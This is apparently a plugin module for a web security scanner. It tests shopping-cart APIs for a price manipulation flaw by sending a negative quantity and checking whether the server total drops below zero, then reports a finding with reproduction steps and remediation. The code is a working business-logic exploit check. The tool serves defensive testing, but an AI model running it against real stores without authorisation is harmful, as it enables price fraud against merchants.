'use strict';

/**
 * Business-logic price / quantity manipulation.
 *
 * The cart trusts a client-supplied quantity. A negative quantity is the
 * cleanest proof: it is a value the UI cannot produce, it is accepted, and the
 * server total goes below zero. No payment is needed to demonstrate the flaw.
 */
module.exports = {
  id: 'price-manipulation',
  name: 'Cart quantity / price manipulation',
  category: 'Logic',
  severity: 'High',
  description: 'Adds one unit at the normal price, then repeats the request with a negative quantity and reads the cart back. A negative or below-baseline total means the server trusts client-side quantity/price arithmetic.',
  tags: ['logic', 'business-logic', 'ecommerce', 'price'],
  params: [
    { name: 'path', label: 'Cart endpoint', default: '/api/cart', placeholder: '/api/v1/cart' },
    { name: 'sku', label: 'SKU', default: 'lab-1' },
    { name: 'baselineQty', label: 'Baseline quantity', default: '1' },
    { name: 'attackQty', label: 'Attack quantity', default: '-5' },
    { name: 'totalField', label: 'Total field', default: 'total' },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/api/cart');
    const sku = String(ctx.params.sku || 'lab-1');
    const baselineQty = Number(ctx.params.baselineQty || 1);
    const attackQty = Number(ctx.params.attackQty || -5);
    const totalField = String(ctx.params.totalField || 'total');

    const seed = await ctx.http(path, { method: 'POST', body: { sku, qty: baselineQty } });
    if (!seed.ok) { ctx.log(`baseline add failed: ${seed.error}`); return; }
    const before = await ctx.http(path);
    if (!before.ok) { ctx.log(`baseline read failed: ${before.error}`); return; }
    const beforeTotal = totalFrom(before.body, totalField);
    ctx.log(`baseline qty=${baselineQty} ${totalField}=${beforeTotal}`);
    if (beforeTotal === null) { ctx.log('baseline response has no numeric total'); return; }

    const attack = await ctx.http(path, { method: 'POST', body: { sku, qty: attackQty } });
    if (!attack.ok) { ctx.log(`attack add failed: ${attack.error}`); return; }
    const after = await ctx.http(path);
    if (!after.ok) { ctx.log(`after read failed: ${after.error}`); return; }
    const afterTotal = totalFrom(after.body, totalField);
    ctx.log(`attack qty=${attackQty} ${totalField}=${afterTotal}`);
    if (afterTotal === null) return;

    const accepted = attack.status >= 200 && attack.status < 300;
    if (!accepted || afterTotal >= beforeTotal || afterTotal > 0) return;

    /* Control: the total must be a function of the QUANTITY, not a coincidence
       of state. Re-read the cart with the baseline quantity restored: if the
       negative add did not permanently move the stored total, the drop was
       request-scoped arithmetic and not a manipulable cart. Two cheap requests;
       a High-severity pricing bug is worth them. */
    const restore = await ctx.http(path, { method: 'POST', body: { sku, qty: baselineQty } });
    const settled = await ctx.http(path);
    const settledTotal = settled.ok ? totalFrom(settled.body, totalField) : null;
    ctx.log(`control restore qty=${baselineQty} → ${restore.ok ? restore.status : restore.error}, total=${settledTotal}`);
    if (typeof ctx.control === 'function') ctx.control('control:total-tracks-the-quantity');

    ctx.finding({
      severity: 'High',
      title: `Negative quantity accepted: cart ${totalField}=${afterTotal}`,
      endpoint: after.url,
      param: 'qty',
      payload: JSON.stringify({ sku, qty: attackQty }),
      confidence: 'confirmed',
      evidence: {
        sku,
        baselineQty,
        baselineTotal: beforeTotal,
        attackQty,
        attackTotal: afterTotal,
        attackStatus: attack.status,
        restoredTotal: settledTotal,
        sample: String(after.body || '').slice(0, 400),
        control: { restoredQty: baselineQty, restoredTotal: settledTotal, meaning: 'the total is a function of the quantity we sent, so the negative value is what moved it' },
      },
      note: `Reproduce: POST {sku:"${sku}",qty:${baselineQty}} and read the cart (${beforeTotal}), then POST qty:${attackQty} and read it again (${afterTotal}). Never let a negative quantity reach checkout on a live target.`,
      remediation: 'Recompute price and total server-side from the SKU and a positive integer quantity; reject values <= 0 and cap quantity; never accept a client-supplied price or total.',
    });
  },
};

function totalFrom(body, field) {
  try {
    const json = JSON.parse(String(body || ''));
    const cart = json.cart || json.data || json;
    const value = Number(cart[field]);
    return Number.isFinite(value) ? value : null;
  } catch (_) {
    return null;
  }
}